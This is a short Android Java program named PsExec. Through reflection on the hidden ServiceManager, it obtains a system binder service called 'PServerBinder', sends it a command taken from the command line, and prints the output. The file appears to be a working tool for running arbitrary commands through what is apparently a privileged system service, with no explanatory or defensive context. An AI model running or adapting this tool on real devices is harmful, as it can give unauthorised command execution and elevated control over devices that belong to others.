import android.os.IBinder;
import android.os.Parcel;

public class PsExec {
    public static void main(String[] a) throws Exception {
        IBinder b = (IBinder) Class.forName("android.os.ServiceManager").getMethod("getService", String.class).invoke(null, "PServerBinder");
        Parcel d = Parcel.obtain(), r = Parcel.obtain();
        d.writeStringArray(new String[]{a[0], "0"});
        b.transact(0, d, r, 0);
        byte[] out = r.createByteArray();
        System.out.print(out == null ? "" : new String(out));
    }
}
